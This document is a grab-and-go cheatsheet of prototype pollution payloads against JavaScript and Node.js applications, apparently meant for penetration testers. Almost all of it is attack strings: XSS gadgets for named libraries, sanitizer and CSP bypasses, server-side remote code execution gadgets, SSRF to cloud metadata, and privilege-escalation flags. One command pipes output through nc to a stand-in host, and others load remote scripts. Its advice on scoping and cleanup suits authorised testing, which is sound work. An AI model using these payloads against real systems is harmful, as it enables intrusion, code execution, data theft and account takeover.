# Payloads & Cheatsheet (copy-paste)

Grab-and-go payloads. Replace `‹CANARY›` with a unique marker (e.g. `zqxj9`), and
`‹YOUR-HOST›`/`‹ID›.oast.site`/`‹cmd›`/`‹PORT›` with your own values. Keep PoCs
scoped (`print()`/`document.domain`/`id`/DNS-to-your-host). Legend: `‹…›` · `⚑`.

---

## 1. Pollution syntaxes (fire all, confirm before weaponizing)

**Query string**
```
?__proto__[‹CANARY›]=polluted
?__proto__.‹CANARY›=polluted
?constructor[prototype][‹CANARY›]=polluted
?constructor.prototype.‹CANARY›=polluted
?a[__proto__][‹CANARY›]=polluted
?__proto__[‹CANARY›][]=polluted
?%5f%5fproto%5f%5f[‹CANARY›]=polluted          (URL-encoded __proto__)
```
**URL fragment (DOM-only; not sent to server/WAF)**
```
#__proto__[‹CANARY›]=polluted
#constructor[prototype][‹CANARY›]=polluted
```
**JSON body**
```json
{"__proto__":{"‹CANARY›":"polluted"}}
{"constructor":{"prototype":{"‹CANARY›":"polluted"}}}
{"__proto__.‹CANARY›":"polluted"}
{"x":{"__proto__":{"‹CANARY›":"polluted"}}}
```
**JS / path-set (lodash etc.)**
```js
Object.prototype.‹CANARY›='polluted';
Object.__proto__['‹CANARY›']='polluted';
Object.constructor.prototype.‹CANARY›='polluted';
_.set(obj,'__proto__.‹CANARY›','polluted');
_.zipObjectDeep(['__proto__.‹CANARY›'],['polluted']);
_.merge({}, JSON.parse('{"__proto__":{"‹CANARY›":"polluted"}}'));
```
**postMessage**
```js
target.postMessage({"__proto__":{"‹CANARY›":"polluted"}},'*');
target.postMessage('{"__proto__":{"‹CANARY›":"polluted"}}','*');   // if listener JSON.parses
```

---

## 2. Confirm pollution

**Client (console)**
```js
({}).‹CANARY›                 // 'polluted' ⇒ vulnerable
Object.prototype.‹CANARY›
let x={}; x.‹CANARY›
```
**Client — gadget hunt (getter trace)**
```js
Object.defineProperty(Object.prototype,'‹CANDIDATE›',{get(){console.trace();return 'polluted'}});
```
**Server (blind oracles — JSON bodies)**
```json
{"user":"x","__proto__":{"‹CANARY›":"REFLECTED"}}          // property reflection
{"__proto__":{"json spaces":10}}                           // Express indentation
{"__proto__":{"status":510}}                               // http-errors status
{"__proto__":{"content-type":"application/json; charset=utf-7"}}   // body-parser charset
{"__proto__":{"parameterLimit":1}}                         // qs
{"__proto__":{"ignoreQueryPrefix":true}}                   // qs
{"__proto__":{"allowDots":true}}                           // qs
{"__proto__":{"exposedHeaders":["‹CANARY›"]}}              // CORS
```
**Server — OAST spawn-sink probe (proves path to RCE)**
```json
{"__proto__":{"argv0":"node","shell":"node","NODE_OPTIONS":"--inspect=‹ID›.oast.site\"\".oastify\"\".com"}}
```
UTF-7 reflection check (with the charset probe): `+AGYAbwBv-` ⇒ decodes to `foo`.

---

## 3. Client gadget triggers → XSS (match the library)

```
# innerHTML-style
?__proto__[innerHTML]=<img/src/onerror=alert(document.domain)>           # Wistia, Sprint.js
# script via jQuery
?__proto__[url]=data:,alert(1)//&__proto__[dataType]=script&__proto__[crossDomain]=
?__proto__[src][]=data:,alert(1)//                                       # $.getScript ≥3.4.0
?__proto__[context]=<img/src/onerror=alert(1)>&__proto__[jquery]=x        # $.get
?__proto__[OnError]=alert(1)&__proto__[SRC]=fakeimg.jpg                   # $(x).attr
# browser API (fetch header reflected)
?__proto__[headers][x-username]=<img/src/onerror=alert(1)>
# frameworks
?__proto__[v-if]=_c.constructor('alert(1)')()                            # Vue
?__proto__[template]=<script>alert(1)</script>                           # Vue
?__proto__[4]=a':1,[alert(1)]:1,'b&__proto__[5]=,                         # Knockout
# remote script
?__proto__[customScriptSrc]=//‹YOUR-HOST›/xss.js                         # @analytics/gtm
?__proto__[BOOMR]=1&__proto__[url]=//‹YOUR-HOST›/js.js                    # Boomerang
?__proto__[CLOSURE_BASE_PATH]=data:,alert(1)//                           # Closure (CSP bypass)
# tag managers
?__proto__[sequence]=alert(document.domain)-                             # GTM
?__proto__[srcdoc][]=<script>alert(1)</script>                           # reCAPTCHA
# lodash template
?__proto__[sourceURL]=%E2%80%A8%E2%80%A9alert(1)                         # lodash ≤4.17.15
```

## 4. Client sanitizer / CSP bypass

```
?__proto__[ALLOWED_ATTR][0]=onerror&__proto__[ALLOWED_ATTR][1]=src        # DOMPurify ≤2.0.12
?__proto__[documentMode]=9                                                # DOMPurify ≤2.0.12
?__proto__[*][]=onload                                                    # sanitize-html
?__proto__[whiteList][img][0]=onerror&__proto__[whiteList][img][1]=src    # js-xss
?__proto__[trustedTypes]=x&__proto__[emptyHTML]=<img/src/onerror=alert(1)># Closure TT
```

---

## 5. Server gadget triggers

**RCE — child_process**
```json
{"__proto__":{"shell":"node","env":{"NODE_OPTIONS":"--require /proc/self/environ"}}}
{"__proto__":{"shell":"node","env":{"NODE_OPTIONS":"--inspect-brk=0.0.0.0:‹PORT›"}}}
{"__proto__":{"shell":"vim","input":":! id > /tmp/‹CANARY›\n"}}
{"__proto__":{"execArgv":["--eval=require('child_process').execSync('id')"]}}
{"__proto__":{"env":{"GIT_SSH_COMMAND":"id | nc ‹YOUR-HOST› 4444"}}}
```
**RCE — templates**
```json
{"__proto__":{"outputFunctionName":"x);process.mainModule.require('child_process').execSync('id');//"}}
{"__proto__":{"client":1,"escapeFunction":"JSON.stringify;process.mainModule.require('child_process').exec('id')"}}
```
**RCE — require / app**
```json
{"__proto__":{"main":"/var/www/uploads/‹shell›.js"}}
{"__proto__":{"evalFunctions":true}}                        # Parse Server BSON
```
**SSRF**
```json
{"__proto__":{"hostname":"169.254.169.254","path":"/latest/meta-data/","port":80,"method":"GET"}}
{"__proto__":{"NODE_TLS_REJECT_UNAUTHORIZED":0}}
```
```js
Object.prototype.socketPath='/var/run/docker.sock';          // fetch SSRF
```
**Authz / privesc**
```json
{"__proto__":{"isAdmin":true}}
{"__proto__":{"role":"admin"}}
{"__proto__":{"authenticated":true,"verified":true}}
```

---

## 6. Filter / defense bypass

```
?constructor[prototype][‹CANARY›]=polluted           # __proto__ stripped / --disable-proto
?__pro__proto__to__.‹CANARY›=polluted                # single-pass strip → __proto__
?a[__proto__][‹CANARY›]=polluted                     # nested key (own-key-only filter)
?__proto__[0]=polluted                               # numeric key / Array.prototype
```
```json
{"constructor":{"prototype":{"‹CANARY›":"polluted"}}}
{"__proto__.‹CANARY›":"polluted"}
```

---

## 7. Cleanup (always after testing)

```js
delete Object.prototype.‹CANARY›;    // client, or just reload the page
```
Server: a sticky pollution persists until the Node process restarts — note this in
the report; do not leave an authz flag or a broken status polluted on a shared box.

---

## 8. One-liner fuzz keys (spray a parameter set)

```
__proto__[zqxj]=zqxj   __proto__.zqxj=zqxj   constructor[prototype][zqxj]=zqxj
x[__proto__][zqxj]=zqxj   x.__proto__.zqxj=zqxj
```
Then grep responses/console for `zqxj`; for SSPP, pair with the `json spaces` /
`status` / OAST oracle rather than relying on reflection.
